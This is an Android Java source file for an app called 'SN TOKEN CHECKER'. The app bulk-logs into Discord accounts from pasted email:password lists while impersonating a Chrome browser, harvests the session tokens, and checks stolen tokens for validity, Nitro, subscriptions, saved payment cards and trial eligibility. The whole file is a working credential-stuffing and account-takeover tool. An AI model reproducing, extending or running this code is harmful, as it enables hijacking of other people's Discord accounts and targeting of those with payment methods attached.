package com.snowwhite.tokenvault;

import android.app.Activity;
import android.app.AlertDialog;
import android.graphics.Color;
import android.graphics.Typeface;
import android.os.Bundle;
import android.text.Editable;
import android.text.InputType;
import android.text.TextWatcher;
import android.view.Gravity;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.IOException;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class MainActivity extends Activity {

    private static final String API = "https://discord.com/api/v9";
    private static final String UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";
    private static final String SUPER = "eyJvcyI6IldpbmRvd3MiLCJicm93c2VyIjoiQ2hyb21lIiwiZGV2aWNlIjoiIiwic3lzdGVtX2xvY2FsZSI6ImVuLVVTIiwiaGFzX2NsaWVudF9tb2RlcyI6ZmFsc2UsImJyb3dzZXJfdXNlcl9hZ2VudCI6Ik1vemlsbGEvNS4wIiwicm93c2VyX3ZlcnNpb24iOiIxMjAuMC4wLjAiLCJvc192ZXJzaW9uIjoiMTAiLCJyZWZlcnJlciI6IiIsInJlZmVycmluZ19kb21haW4iOiIiLCJyZWZlcnJlcl9jdXJyZW50IjoiIiwicmVsZWFzZV9jaGFubmVsIjoic3RhYmxlIiwiY2xpZW50X2J1aWxkX251bWJlciI6MjUwMDAwLCJjbGllbnRfZXZlbnRfc291cmNlIjpudWxsfQ==";
    private static final Pattern TOKEN_PATTERN = Pattern.compile("(?:mfa\\.[A-Za-z0-9_-]{84}|[MN][A-Za-z0-9_-]{23,28}\\.[A-Za-z0-9_-]{6}\\.[A-Za-z0-9_-]{27,40})");

    private EditText tokenInput;
    private TextView countView;
    private TextView summaryView;
    private TextView outputView;
    private Button extractBtn;
    private Button checkBtn;
    private final ExecutorService executor = Executors.newFixedThreadPool(4);
    private final OkHttpClient client = new OkHttpClient.Builder()
            .followRedirects(true)
            .followSslRedirects(true)
            .connectTimeout(12, TimeUnit.SECONDS)
            .readTimeout(12, TimeUnit.SECONDS)
            .build();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.parseColor("#EAF7FF"));
        root.setPadding(24, 30, 24, 20);

        TextView title = new TextView(this);
        title.setText("SN TOKEN CHECKER");
        title.setTextColor(Color.parseColor("#0C4A6E"));
        title.setTextSize(20);
        title.setTypeface(Typeface.DEFAULT_BOLD);

        TextView sub = new TextView(this);
        sub.setText("Extract email:pass • Bulk Check • Nitro • Trials");
        sub.setTextColor(Color.parseColor("#2196B8"));
        sub.setTextSize(12);
        sub.setPadding(0, 2, 0, 10);

        countView = new TextView(this);
        countView.setText("Tokens detected: 0");
        countView.setTextColor(Color.parseColor("#0C4A6E"));
        countView.setTextSize(13);
        countView.setTypeface(Typeface.DEFAULT_BOLD);
        countView.setPadding(0, 0, 0, 6);

        tokenInput = new EditText(this);
        tokenInput.setHint("Paste tokens OR email:pass (one per line)");
        tokenInput.setHintTextColor(Color.parseColor("#64748B"));
        tokenInput.setTextColor(Color.parseColor("#0C4A6E"));
        tokenInput.setBackgroundColor(Color.WHITE);
        tokenInput.setPadding(20, 14, 20, 14);
        tokenInput.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_FLAG_MULTI_LINE);
        tokenInput.setGravity(Gravity.TOP | Gravity.START);
        tokenInput.setLayoutParams(new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1.5f));

        tokenInput.addTextChangedListener(new TextWatcher() {
            @Override public void beforeTextChanged(CharSequence s, int start, int count, int after) {}
            @Override public void onTextChanged(CharSequence s, int start, int before, int count) {}
            @Override public void afterTextChanged(Editable s) {
                countView.setText("Tokens detected: " + extractTokens(s.toString()).size());
            }
        });

        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        btnRow.setPadding(0, 8, 0, 8);

        extractBtn = new Button(this);
        extractBtn.setText("Extract");
        extractBtn.setAllCaps(false);
        extractBtn.setTextColor(Color.WHITE);
        extractBtn.setTextSize(14);
        extractBtn.setTypeface(Typeface.DEFAULT_BOLD);
        extractBtn.setBackgroundColor(Color.parseColor("#2196F3"));
        LinearLayout.LayoutParams eLp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        eLp.setMargins(0, 0, 8, 0);
        extractBtn.setLayoutParams(eLp);
        extractBtn.setOnClickListener(v -> startExtract());

        checkBtn = new Button(this);
        checkBtn.setText("Check All");
        checkBtn.setAllCaps(false);
        checkBtn.setTextColor(Color.WHITE);
        checkBtn.setTextSize(14);
        checkBtn.setTypeface(Typeface.DEFAULT_BOLD);
        checkBtn.setBackgroundColor(Color.parseColor("#45BDF5"));
        LinearLayout.LayoutParams cLp = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        cLp.setMargins(8, 0, 0, 0);
        checkBtn.setLayoutParams(cLp);
        checkBtn.setOnClickListener(v -> startCheck());

        btnRow.addView(extractBtn);
        btnRow.addView(checkBtn);

        summaryView = new TextView(this);
        summaryView.setText("valid: 0  •  invalid: 0  •  nitro: 0  •  trial: 0");
        summaryView.setTextColor(Color.parseColor("#0C4A6E"));
        summaryView.setTextSize(12);
        summaryView.setTypeface(Typeface.DEFAULT_BOLD);
        summaryView.setPadding(0, 0, 0, 6);

        outputView = new TextView(this);
        outputView.setTextColor(Color.parseColor("#0C4A6E"));
        outputView.setTextSize(13);
        outputView.setPadding(18, 14, 18, 14);
        outputView.setBackgroundColor(Color.WHITE);
        outputView.setTextIsSelectable(true);

        ScrollView scroll = new ScrollView(this);
        scroll.setLayoutParams(new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 2.5f));
        scroll.addView(outputView);

        root.addView(title);
        root.addView(sub);
        root.addView(countView);
        root.addView(tokenInput);
        root.addView(btnRow);
        root.addView(summaryView);
        root.addView(scroll);

        setContentView(root);
    }

    private Request.Builder baseBuilder(String url) {
        return new Request.Builder()
                .url(url)
                .header("User-Agent", UA)
                .header("Accept", "*/*")
                .header("Accept-Language", "en-US,en;q=0.9")
                .header("Origin", "https://discord.com")
                .header("Referer", "https://discord.com/login")
                .header("X-Super-Properties", SUPER);
    }

    private List<String> parseCreds(String raw) {
        List<String> out = new ArrayList<>();
        for (String line : raw.split("\n")) {
            String l = line.trim();
            if (l.contains(":") && !l.startsWith("MT") && !l.startsWith("MZ") && !l.startsWith("mfa")) {
                out.add(l);
            }
        }
        return out;
    }

    private List<String> extractTokens(String raw) {
        List<String> out = new ArrayList<>();
        Matcher m = TOKEN_PATTERN.matcher(raw);
        while (m.find()) {
            String t = m.group();
            if (!out.contains(t)) out.add(t);
        }
        return out;
    }

    private void startExtract() {
        List<String> creds = parseCreds(tokenInput.getText().toString());
        if (creds.isEmpty()) {
            Toast.makeText(this, "No email:pass found", Toast.LENGTH_SHORT).show();
            return;
        }
        extractBtn.setEnabled(false);
        checkBtn.setEnabled(false);
        outputView.setText("extracting " + creds.size() + " accounts...\n");

        executor.execute(() -> {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < creds.size(); i++) {
                String c = creds.get(i);
                String[] parts = c.split(":", 2);
                String email = parts[0];
                String pass = parts.length > 1 ? parts[1] : "";
                String res = loginAccount(email, pass);
                sb.append("#").append(i + 1).append(" ").append(email).append(" -> ").append(res).append("\n");
                String cur = sb.toString();
                runOnUiThread(() -> outputView.setText(cur));
            }
            runOnUiThread(() -> {
                extractBtn.setEnabled(true);
                checkBtn.setEnabled(true);
                Toast.makeText(this, "Extract done", Toast.LENGTH_SHORT).show();
            });
        });
    }

    private String loginAccount(String email, String pass) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("login", email);
            payload.put("password", pass);
            payload.put("undelete", false);

            Request req = baseBuilder(API + "/auth/login")
                    .header("Content-Type", "application/json")
                    .post(RequestBody.create(payload.toString(), MediaType.parse("application/json; charset=utf-8")))
                    .build();

            try (Response resp = client.newCall(req).execute()) {
                int code = resp.code();
                String body = resp.body() != null ? resp.body().string() : "";

                if (code == 200) {
                    JSONObject o = new JSONObject(body);
                    String token = o.optString("token", "");
                    if (!token.isEmpty()) {
                        return "TOKEN " + token;
                    }
                    return "NO_TOKEN";
                }
                if (code == 400) {
                    JSONObject o = new JSONObject(body);
                    // captcha or 2FA or invalid
                    String captcha = o.optString("captcha_key", "");
                    if (!captcha.isEmpty()) return "CAPTCHA";
                    return "BAD_CREDS";
                }
                if (code == 429) {
                    return "RATELIMIT";
                }
                return "HTTP " + code;
            }
        } catch (Exception e) {
            return "ERR " + e.getClass().getSimpleName();
        }
    }

    private void startCheck() {
        List<String> tokens = extractTokens(tokenInput.getText().toString());
        if (tokens.isEmpty()) {
            Toast.makeText(this, "No token found", Toast.LENGTH_SHORT).show();
            return;
        }
        checkBtn.setEnabled(false);
        extractBtn.setEnabled(false);
        checkBtn.setText("Checking " + tokens.size() + "...");
        outputView.setText("");
        final int total = tokens.size();
        final int[] done = {0}, validCnt = {0}, invalidCnt = {0}, nitroCnt = {0}, trialCnt = {0};
        final StringBuilder results = new StringBuilder();

        for (int i = 0; i < total; i++) {
            final int idx = i + 1;
            final String tok = tokens.get(i);
            executor.execute(() -> {
                TokenResult res = checkToken(tok);
                synchronized (results) {
                    results.append("#").append(idx).append(" ")
                           .append(res.valid ? "VALID    " : "INVALID  ")
                           .append(res.username)
                           .append("\n  Nitro: ").append(res.nitro)
                           .append("\n  Sub:   ").append(res.sub)
                           .append("\n  Trial: ").append(res.trial)
                           .append("\n  Cards: ").append(res.cards)
                           .append("\n  Token: ").append(tok)
                           .append("\n\n");
                    done[0]++;
                    if (res.valid) {
                        validCnt[0]++;
                        if (!res.nitro.equals("none")) nitroCnt[0]++;
                        if (res.trial.equals("eligible")) trialCnt[0]++;
                    } else {
                        invalidCnt[0]++;
                    }
                    final String outStr = results.toString();
                    final int d = done[0], vc = validCnt[0], inv = invalidCnt[0], n = nitroCnt[0], t = trialCnt[0];
                    runOnUiThread(() -> {
                        outputView.setText(outStr);
                        summaryView.setText("done: " + d + "/" + total + "  •  valid: " + vc
                                + "  •  invalid: " + inv + "  •  nitro: " + n + "  •  trial: " + t);
                        if (d >= total) {
                            checkBtn.setEnabled(true);
                            extractBtn.setEnabled(true);
                            checkBtn.setText("Check All");
                        }
                    });
                }
            });
        }
    }

    static class TokenResult {
        boolean valid;
        String username = "?", nitro = "none", sub = "none", trial = "no";
        int cards = 0;
    }

    private TokenResult checkToken(String token) {
        TokenResult res = new TokenResult();
        try {
            Request req = baseBuilder(API + "/users/@me")
                    .header("Authorization", token)
                    .build();
            try (Response resp = client.newCall(req).execute()) {
                int code = resp.code();
                String body = resp.body() != null ? resp.body().string() : "";
                if (code != 200) {
                    res.valid = false;
                    if (code == 401) {
                        int dc = -1;
                        try { dc = new JSONObject(body).optInt("code", -1); } catch (Exception ignored) {}
                        res.username = "HTTP401 " + dc;
                    } else if (code == 429) res.username = "RATELIMIT";
                    else res.username = "ERR " + code;
                    return res;
                }
                res.valid = true;
                JSONObject u = new JSONObject(body);
                res.username = u.optString("username", "?");
                int premium = u.optInt("premium_type", 0);
                res.nitro = premium == 0 ? "none" : premium == 1 ? "nitro_classic" : premium == 2 ? "nitro" : premium == 3 ? "nitro_basic" : "unknown";

                Request subReq = baseBuilder(API + "/billing/subscriptions")
                        .header("Authorization", token).build();
                try (Response sr = client.newCall(subReq).execute()) {
                    if (sr.code() == 200 && sr.body() != null) {
                        JSONArray arr = new JSONArray(sr.body().string());
                        if (arr.length() > 0) res.sub = arr.getJSONObject(0).optString("type", "sub");
                    }
                } catch (Exception ignored) {}

                Request payReq = baseBuilder(API + "/billing/payment-sources")
                        .header("Authorization", token).build();
                try (Response pr = client.newCall(payReq).execute()) {
                    if (pr.code() == 200 && pr.body() != null) res.cards = new JSONArray(pr.body().string()).length();
                } catch (Exception ignored) {}

                Request eligReq = baseBuilder(API + "/billing/nitro-eligibility")
                        .header("Authorization", token).build();
                try (Response er = client.newCall(eligReq).execute()) {
                    if (er.code() == 200 && er.body() != null) {
                        String eb = er.body().string();
                        if (!eb.isEmpty() && !eb.equals("null") && !eb.equals("{}")) res.trial = "eligible";
                    }
                } catch (Exception ignored) {}
                return res;
            }
        } catch (Exception e) {
            res.valid = false;
            res.username = "ERR";
            return res;
        }
    }
}
